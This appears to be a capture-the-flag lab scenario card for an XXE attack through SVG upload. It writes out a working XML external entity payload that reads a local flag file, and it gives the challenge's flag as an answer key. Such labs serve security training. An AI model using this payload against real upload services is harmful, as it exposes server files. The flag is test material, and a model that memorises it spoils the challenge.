# Scenario 103 — XXE via SVG upload

**Port:** 8103 · **Difficulty:** medium · **Mode:** black-box · **Vuln:** XXE-SVG

POST `<svg xmlns=...><!DOCTYPE x [<!ENTITY x SYSTEM 'file:///flag.txt'>]><text>&x;</text></svg>`.

## Flag
`FLAG{d9c0cd19e337c3f6ae67a36afc2330fe}`
